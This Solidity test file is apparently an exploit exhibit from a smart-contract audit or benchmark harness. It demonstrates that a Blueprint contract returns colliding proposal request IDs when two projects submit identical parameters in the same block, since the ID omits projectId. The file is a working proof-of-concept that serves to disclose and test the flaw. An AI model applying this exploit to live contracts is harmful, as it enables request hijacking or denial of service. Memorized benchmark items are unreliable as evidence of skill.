// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L12_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        string memory recParam = "base64RecParam";
        string memory serverURL = "https://example.com";

        // Multi-block boundary: timestamp changes, so IDs differ.
        vm.warp(1000);
        vm.prank(attacker);
        bytes32 p1 = blueprint.createProjectID();

        vm.warp(1001);
        vm.prank(attacker);
        bytes32 p2 = blueprint.createProjectID();
        assertTrue(p1 != p2, "timestamp did not change project ID");

        // Same-block collision via proposal requests: requestID omits projectId,
        // so two distinct projects with identical params in one block collide.
        bytes32 projA = keccak256("projA");
        bytes32 projB = keccak256("projB");

        vm.warp(2000);
        vm.startPrank(attacker);
        bytes32 idA = blueprint.createProjectIDAndProposalRequest(projA, recParam, serverURL);
        bytes32 idB = blueprint.createProjectIDAndProposalRequest(projB, recParam, serverURL);
        vm.stopPrank();

        // Harmful outcome: both succeed and produce the same requestID.
        assertEq(idA, idB, "proposal request IDs did not collide");
    }
}
